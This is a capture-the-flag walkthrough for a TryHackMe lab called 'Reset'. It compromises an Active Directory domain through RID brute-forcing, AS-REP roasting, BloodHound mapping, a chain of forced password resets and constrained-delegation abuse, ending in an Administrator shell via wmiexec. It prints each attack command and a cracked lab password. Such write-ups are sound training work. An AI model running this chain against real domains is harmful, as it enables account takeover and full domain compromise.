# Reset

<figure><img src="../.gitbook/assets/image (1) (1).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://tryhackme.com/room/resetui" %}

***

First , Let's use The `nmap` scan to check the which services is running .

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
sudo nmap -sV -sV -Pn -T4 -A 10.48.136.169
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (989).png" alt=""><figcaption></figcaption></figure>

Add The Domain and DNS name in the `hosts` file !

```
cat /etc/hosts
```

<figure><img src="../.gitbook/assets/image (990).png" alt=""><figcaption></figcaption></figure>

We use `nxc` to brute-force user `RIDs` and extract valid domain accounts:

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
nxc smb thm.corp -u guest -p '' --rid-brute | grep 'SidTypeUser' | awk -F'\\' '{print $2}' | awk '{print $1}' > valid-users.txt
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (991).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (992).png" alt=""><figcaption></figcaption></figure>

Next, we look for users with the `Do not require pre-auth` flag enabled, allowing offline password cracking via AS-REP Roasting:

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
impacket-GetNPUsers 'thm.corp/' -no-pass -usersfile valid-users.txt -outputfile asrep.hashes
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (993).png" alt=""><figcaption></figcaption></figure>

We visualize and map the Active Directory environment using BloodHound data collected via `bloodhound-python`, which collects and exports information like group memberships, sessions, local admins, `ACLs`, trusts :

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
bloodhound-python -u 'TABATHA_BRITT' -p 'marlboro(1985)' -d thm.corp -ns 10.48.136.169 -dc thm.corp -c all --zip
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (994).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (995).png" alt=""><figcaption></figcaption></figure>

We chain reset:

```abap
From tabatha_britt → shawna_bray → cruz_hall → darla_winters :
```

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
bloodyAD --dc-ip 10.48.136.169 -d thm.corp -u 'TABATHA_BRITT' -p '<TABATHA_PASSWORD>' set password shawna_bray 'P@ssword123'
```
{% endcode %}

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
bloodyAD --dc-ip 10.48.136.169 -d thm.corp -u 'shawna_bray' -p 'P@ssword123' set password cruz_hall 'P@ssword123'
```
{% endcode %}

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
bloodyAD --dc-ip 10.48.136.169 -d thm.corp -u 'cruz_hall' -p 'P@ssword123' set password darla_winters 'P@ssword123'
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (996).png" alt=""><figcaption></figcaption></figure>

Using `getST.py`, we exploit `S4U2Self + S4U2Proxy` to impersonate the Administrator user.

Since `darla_winters` is trusted to delegate to `cifs/HAYSTACK`, we:

* Request a ticket for Administrator
* Save it to .ccache
* Use it to impersonate Administrator via SMB (CIFS)

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
impacket-getST -k -impersonate Administrator -spn cifs/HAYSTACK.THM.CORP THM.CORP/DARLA_WINTERS
```
{% endcode %}

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
export KRB5CCNAME=Administrator@cifs_HAYSTACK.THM.CORP@THM.CORP.ccache
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (997).png" alt=""><figcaption></figcaption></figure>

Root Access !

{% code overflow="wrap" lineNumbers="true" expandable="true" %}
```
impacket-wmiexec THM.CORP/Administrator@HAYSTACK.THM.CORP -k -no-pass
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (998).png" alt=""><figcaption></figcaption></figure>
